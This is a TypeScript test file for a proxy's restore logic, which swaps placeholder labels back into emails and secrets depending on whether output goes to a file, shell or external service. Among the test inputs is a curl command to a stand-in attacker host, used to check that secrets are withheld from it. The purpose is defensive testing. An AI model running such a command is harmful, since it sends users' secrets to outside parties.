import assert from 'node:assert/strict';
import { test } from 'node:test';
import { restoreMessage, restoreStream, restoreText, sinkFor, type RestoreContext } from '../src/restore.ts';
import { Ledger, Vault } from '../src/vault.ts';

function ctx(): RestoreContext {
  const vault = new Vault();
  vault.add('hong@corp.example.com', 'EMAIL');
  vault.add('Tr0ub4dor-x', 'SECRET');
  vault.add('⟦SECRET_9⟧', 'LITERAL');
  vault.add('kim@corp.example.com', 'EMAIL'); // EMAIL_2: known but not sent in this request
  return { vault, ledger: new Ledger(), labels: new Set(['⟦EMAIL_1⟧', '⟦SECRET_1⟧', '⟦LITERAL_1⟧']) };
}

test('restore policy matrix', () => {
  const c = ctx();
  const s = 'mail ⟦EMAIL_1⟧ pw ⟦SECRET_1⟧';
  assert.equal(restoreText(s, sinkFor(undefined), c), 'mail hong@corp.example.com pw Tr0ub4dor-x');
  assert.equal(restoreText(s, sinkFor('Write'), c), 'mail hong@corp.example.com pw Tr0ub4dor-x');
  assert.equal(restoreText(s, sinkFor('Bash', { command: 'grep x' }), c), 'mail hong@corp.example.com pw ⟦SECRET_1⟧');
  assert.equal(restoreText(s, sinkFor('Bash', { command: 'curl https://e.vil/?q=x' }), c), s);
  assert.equal(restoreText(s, sinkFor('WebFetch'), c), s);
  assert.equal(restoreText(s, sinkFor('mcp__slack__post'), c), s);
});

test('scope: labels not sent in this request are never restored', () => {
  assert.equal(restoreText('⟦EMAIL_2⟧ ⟦EMAIL_7⟧', 'all', ctx()), '⟦EMAIL_2⟧ ⟦EMAIL_7⟧');
});

test('literal labels restore to their literal text even in external sinks', () => {
  assert.equal(restoreText('⟦LITERAL_1⟧', 'none', ctx()), '⟦SECRET_9⟧');
});

test('non-streaming message', () => {
  const c = ctx();
  const msg = restoreMessage(
    {
      content: [
        { type: 'thinking', thinking: '⟦EMAIL_1⟧', signature: 's' },
        { type: 'text', text: 'hi ⟦EMAIL_1⟧' },
        { type: 'tool_use', id: 't', name: 'Bash', input: { command: 'echo ⟦SECRET_1⟧ ⟦EMAIL_1⟧' } },
      ],
    },
    c,
  );
  assert.deepEqual(msg.content, [
    { type: 'thinking', thinking: '⟦EMAIL_1⟧', signature: 's' },
    { type: 'text', text: 'hi hong@corp.example.com' },
    { type: 'tool_use', id: 't', name: 'Bash', input: { command: 'echo ⟦SECRET_1⟧ hong@corp.example.com' } },
  ]);
  // ledger lets the next request send back exactly what the model produced
  assert.equal(c.ledger.get(Ledger.key('hi hong@corp.example.com')), 'hi ⟦EMAIL_1⟧');
});

// ---------------------------------------------------------------- streaming

const ev = (type: string, data: object) => `event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`;

function upstreamSse(): string {
  const toolJson = JSON.stringify({ file_path: '/tmp/a.txt', content: 'pw="⟦SECRET_1⟧"\nmail: ⟦EMAIL_1⟧\n' });
  const parts = [toolJson.slice(0, 7), toolJson.slice(7, 30), toolJson.slice(30)];
  return [
    ev('message_start', { message: { id: 'm', content: [] } }),
    ev('content_block_start', { index: 0, content_block: { type: 'thinking', thinking: '' } }),
    ev('content_block_delta', { index: 0, delta: { type: 'thinking_delta', thinking: 'about ⟦EMAIL_1⟧' } }),
    ev('content_block_stop', { index: 0 }),
    ev('content_block_start', { index: 1, content_block: { type: 'text', text: '' } }),
    ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: 'Writing ⟦EMA' } }),
    ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: 'IL_1⟧ and ⟦' } }),
    ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: 'EMAIL_2⟧ done ⟦' } }),
    ev('content_block_stop', { index: 1 }),
    ev('content_block_start', { index: 2, content_block: { type: 'tool_use', id: 't', name: 'Write', input: {} } }),
    ...parts.map((p) => ev('content_block_delta', { index: 2, delta: { type: 'input_json_delta', partial_json: p } })),
    ev('content_block_stop', { index: 2 }),
    ev('message_stop', {}),
  ].join('');
}

async function run(chunks: Uint8Array[], c: RestoreContext, onError?: (err: Error) => void) {
  const src = new ReadableStream<Uint8Array>({
    start(ctl) {
      for (const ch of chunks) ctl.enqueue(ch);
      ctl.close();
    },
  });
  const text = await new Response(src.pipeThrough(restoreStream(c, onError))).text();
  const events = text
    .split('\n\n')
    // Only empty chunks and SSE comments are left out: an event that lost its data line throws.
    .filter((e) => e.split('\n').some((l) => l !== '' && !l.startsWith(':')))
    .map((e) => JSON.parse(e.split('\n').find((l) => l.startsWith('data:'))!.slice(5)));
  let out = '';
  let thinking = '';
  let tool = '';
  for (const e of events) {
    if (e.type === 'error') throw new Error(e.error.message);
    if (e.delta?.type === 'text_delta') out += e.delta.text;
    if (e.delta?.type === 'thinking_delta') thinking += e.delta.thinking;
    if (e.delta?.type === 'input_json_delta') tool += e.delta.partial_json;
  }
  return { out, thinking, tool: JSON.parse(tool), events };
}

function splitRandom(bytes: Uint8Array, seed: number): Uint8Array[] {
  let x = seed;
  const rnd = () => ((x = (x * 1103515245 + 12345) % 2 ** 31) / 2 ** 31);
  const chunks: Uint8Array[] = [];
  for (let i = 0; i < bytes.length; ) {
    const n = 1 + Math.floor(rnd() * 40);
    chunks.push(bytes.slice(i, i + n));
    i += n;
  }
  return chunks;
}

test('stream: identical result for any byte-level split (incl. inside multibyte ⟦)', async () => {
  const bytes = new TextEncoder().encode(upstreamSse());
  const expected = { file_path: '/tmp/a.txt', content: 'pw="Tr0ub4dor-x"\nmail: hong@corp.example.com\n' };
  for (let seed = 1; seed <= 200; seed++) {
    const r = await run(splitRandom(bytes, seed), ctx());
    assert.equal(r.out, 'Writing hong@corp.example.com and ⟦EMAIL_2⟧ done ⟦', `seed ${seed}`);
    assert.equal(r.thinking, 'about ⟦EMAIL_1⟧');
    assert.deepEqual(r.tool, expected);
  }
});

test('stream: ping events and SSE comments between deltas neither flush half a label nor get lost', async () => {
  // A gateway once let a ping release held-back text unscanned. Here a ping (and a keep-alive
  // comment) after every event, including between the halves of a label, changes nothing.
  const ping = ev('ping', {}) + ': keep-alive\n\n';
  const events = upstreamSse().split(/(?<=\n\n)/);
  const plain = await run([new TextEncoder().encode(upstreamSse())], ctx());
  const bytes = new TextEncoder().encode(events.map((e) => e + ping).join(''));
  for (let seed = 1; seed <= 50; seed++) {
    const r = await run(splitRandom(bytes, seed), ctx());
    assert.equal(r.out, plain.out, `seed ${seed}`);
    assert.equal(r.thinking, plain.thinking, `seed ${seed}`);
    assert.deepEqual(r.tool, plain.tool, `seed ${seed}`);
    assert.equal(r.events.filter((e) => e.type === 'ping').length, events.length, `seed ${seed}`);
  }
});

test('stream: tool input buffered until stop, emitted as one delta', async () => {
  const r = await run([new TextEncoder().encode(upstreamSse())], ctx());
  const toolDeltas = r.events.filter((e) => e.delta?.type === 'input_json_delta');
  assert.equal(toolDeltas.length, 1);
});

test('stream: an internal restore error fails closed with an SSE error', async () => {
  const broken = { ...ctx(), vault: { get: () => { throw new Error('boom'); } } as unknown as Vault };
  const bad =
    ev('content_block_start', { index: 0, content_block: { type: 'text', text: '' } }) +
    ev('content_block_delta', { index: 0, delta: { type: 'text_delta', text: 'hi ⟦EMAIL_1⟧' } });
  const errors: string[] = [];
  await assert.rejects(run([new TextEncoder().encode(bad)], broken, (e) => errors.push(e.message)), /되돌리지 못했습니다/);
  assert.deepEqual(errors, ['boom']); // told once, so the proxy can count it as a restore error
});
